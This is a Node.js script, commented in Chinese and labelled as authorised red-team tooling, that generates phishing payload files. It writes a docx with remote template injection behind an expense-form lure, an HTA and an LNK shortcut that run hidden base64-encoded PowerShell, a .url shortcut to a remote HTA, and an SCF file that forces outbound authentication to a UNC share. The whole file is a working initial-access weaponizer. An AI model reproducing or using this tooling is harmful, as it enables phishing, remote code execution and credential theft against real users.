#!/usr/bin/env node
// doc_weaponize.mjs — 授权红队投递物生成：docx 远程模板 / HTA / LNK / URL / SCF
// 用法: node doc_weaponize.mjs --kind docx-remote|hta|lnk|url|scf --out <path> [--url <remote>] [--ps <ps>] [--bg] [--lure <text>] [--target <exe>] [--args <args>] [--verify <file>]
import { writeFileSync, readFileSync, existsSync, mkdirSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { spawnSync } from "node:child_process";

const argv = process.argv.slice(2);
const flags = {}; const rest = [];
for (let i = 0; i < argv.length; i++) {
  const a = argv[i];
  if (a.startsWith("--")) { flags[a.slice(2)] = (i + 1 < argv.length && !argv[i + 1].startsWith("--")) ? argv[++i] : true; }
  else rest.push(a);
}
const out = flags.out || rest[0];
const kind = String(flags.kind || "").toLowerCase();

function crc32(buf) {
  let table = crc32.table;
  if (!table) {
    table = crc32.table = new Uint32Array(256);
    for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; table[n] = c >>> 0; }
  }
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) c = table[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}
function zipStore(entries) {
  const chunks = []; const central = []; let offset = 0;
  for (const [name, content] of entries) {
    const nameBuf = Buffer.from(name, "utf8"); const data = Buffer.isBuffer(content) ? content : Buffer.from(content, "utf8");
    const crc = crc32(data); const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(0x0800, 6); local.writeUInt16LE(0, 8);
    local.writeUInt16LE(0, 10); local.writeUInt16LE(0, 12); local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22); local.writeUInt16LE(nameBuf.length, 26); local.writeUInt16LE(0, 28);
    chunks.push(local, nameBuf, data);
    const cd = Buffer.alloc(46); cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt16LE(0x0800, 8); cd.writeUInt16LE(0, 10);
    cd.writeUInt16LE(0, 12); cd.writeUInt16LE(0, 14); cd.writeUInt32LE(crc, 16); cd.writeUInt32LE(data.length, 20); cd.writeUInt32LE(data.length, 24); cd.writeUInt16LE(nameBuf.length, 28); cd.writeUInt16LE(0, 30); cd.writeUInt16LE(0, 32); cd.writeUInt16LE(0, 34); cd.writeUInt16LE(0, 36); cd.writeUInt32LE(0, 38); cd.writeUInt32LE(offset, 42);
    central.push(cd, nameBuf); offset += local.length + nameBuf.length + data.length;
  }
  const centralBuf = Buffer.concat(central); const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(0, 4); end.writeUInt16LE(0, 6); end.writeUInt16LE(entries.length, 8); end.writeUInt16LE(entries.length, 10); end.writeUInt32LE(centralBuf.length, 12); end.writeUInt32LE(offset, 16); end.writeUInt16LE(0, 20);
  return Buffer.concat([...chunks, centralBuf, end]);
}
function psCommand(ps, bg) {
  let cmd = String(ps || "Start-Process calc.exe");
  if (bg) cmd = `Start-Process -WindowStyle Hidden powershell -ArgumentList '-NoP','-w','h','-enc',[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(${JSON.stringify(cmd)}))`;
  return cmd;
}
function xmlEsc(s) { return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;"); }

if (flags.verify) {
  const p = resolve(String(flags.verify)); const data = readFileSync(p); const text = data.toString("utf8"); let info = { file: p, exists: true };
  if (p.endsWith(".docx")) {
    const s = data.toString("latin1");
    info.zip = s.slice(0, 2) === "PK"; info.hasSettings = s.includes("word/settings.xml"); info.hasExternalRel = /attachedTemplate[^<]*Target="[^"]+"/.test(text) || text.includes("attachedTemplate"); info.hasHttp = /TargetMode="External"/.test(text);
    info.ok = info.zip && info.hasSettings && info.hasExternalRel;
  } else if (p.endsWith(".hta")) { info.hasWScript = /WScript\.Shell|ActiveXObject/.test(text); info.hasPowerShell = /powershell/i.test(text); info.ok = info.hasWScript && info.hasPowerShell; }
  else if (p.endsWith(".lnk")) { info.isLnk = data.length > 76 && data.readUInt32LE(0) === 0x4c; info.ok = info.isLnk; }
  else { info.ok = data.length > 0; }
  console.log(JSON.stringify(info, null, 2)); process.exit(info.ok ? 0 : 1);
}
if (!out || !kind) { console.error("usage: --kind docx-remote|hta|lnk|url|scf --out <path> ..."); process.exit(2); }
const outPath = resolve(out); mkdirSync(dirname(outPath), { recursive: true });

if (kind === "docx-remote") {
  const remote = String(flags.url || "http://127.0.0.1:8000/hook.dotm");
  const lure = String(flags.lure || "Q4 报销单 — 点击启用编辑");
  const ct = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
</Types>`;
  const rels = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`;
  const doc = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>${xmlEsc(lure)}</w:t></w:r></w:p><w:sectPr/></w:body></w:document>`;
  const settings = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>`;
  const srels = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="${xmlEsc(remote)}" TargetMode="External"/></Relationships>`;
  const buf = zipStore([["[Content_Types].xml", ct], ["_rels/.rels", rels], ["word/document.xml", doc], ["word/settings.xml", settings], ["word/_rels/settings.xml.rels", srels]]);
  writeFileSync(outPath, buf);
  console.log(JSON.stringify({ ok: true, kind, out: outPath, remote, bytes: buf.length, files: 5, run: `unzip -l "${outPath}" && unzip -p "${outPath}" word/_rels/settings.xml.rels` }, null, 2));
} else if (kind === "hta") {
  const ps = String(flags.ps || "Start-Process calc.exe");
  const b64 = Buffer.from(ps, "utf16le").toString("base64");
  const html = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>${xmlEsc(flags.title || "Company Portal")}</title><HTA:APPLICATION ID="o" SHOWINTASKBAR="no" WINDOWSTATE="minimize" /></head><body><script>
var s=new ActiveXObject("WScript.Shell");
s.Run('powershell.exe -NoP -w h -enc ${b64}',0,false);
window.close();
</script></body></html>`;
  writeFileSync(outPath, html, "utf8");
  console.log(JSON.stringify({ ok: true, kind, out: outPath, encoded: b64, run: `mshta "${outPath}"` }, null, 2));
} else if (kind === "lnk") {
  const target = String(flags.target || "powershell.exe");
  let args = String(flags.args || "");
  if (!args && flags.ps) { const b64 = Buffer.from(String(flags.ps), "utf16le").toString("base64"); args = `-NoP -w h -enc ${b64}`; }
  if (!args) args = "-NoP -w h -enc SQBFAFgA";
  const icon = String(flags.icon || "C:\\Windows\\System32\\notepad.exe,0");
  const ps = `$s=(New-Object -ComObject WScript.Shell).CreateShortcut(${JSON.stringify(outPath)});$s.TargetPath=${JSON.stringify(target)};$s.Arguments=${JSON.stringify(args)};$s.IconLocation=${JSON.stringify(icon)};$s.WindowStyle=7;$s.Save()`;
  const r = spawnSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-Command", ps], { encoding: "utf8", timeout: 30000 });
  if (r.status !== 0 || !existsSync(outPath)) { console.error(JSON.stringify({ ok: false, kind, error: String(r.stderr || r.error || "powershell failed") })); process.exit(1); }
  console.log(JSON.stringify({ ok: true, kind, out: outPath, target, args, bytes: readFileSync(outPath).length, verify: `powershell -NoProfile -Command "(New-Object -ComObject WScript.Shell).CreateShortcut('${outPath.replace(/'/g, "''")}').TargetPath"` }, null, 2));
} else if (kind === "url") {
  const url = String(flags.url || "http://127.0.0.1:8000/lure.hta");
  const txt = `[InternetShortcut]\nURL=${url}\nIconFile=C:\\Windows\\System32\\shell32.dll\nIconIndex=1\n`;
  writeFileSync(outPath, txt, "utf8");
  console.log(JSON.stringify({ ok: true, kind, out: outPath, url, bytes: Buffer.byteLength(txt) }, null, 2));
} else if (kind === "scf") {
  const url = String(flags.url || "\\\\127.0.0.1\\share\\lure.lnk");
  const txt = `[Shell]\nCommand=2\nIconFile=${url}\n[Taskbar]\nCommand=ToggleDesktop\n`;
  writeFileSync(outPath, txt, "utf8");
  console.log(JSON.stringify({ ok: true, kind, out: outPath, unc: url }, null, 2));
} else { console.error("unknown kind: " + kind); process.exit(2); }
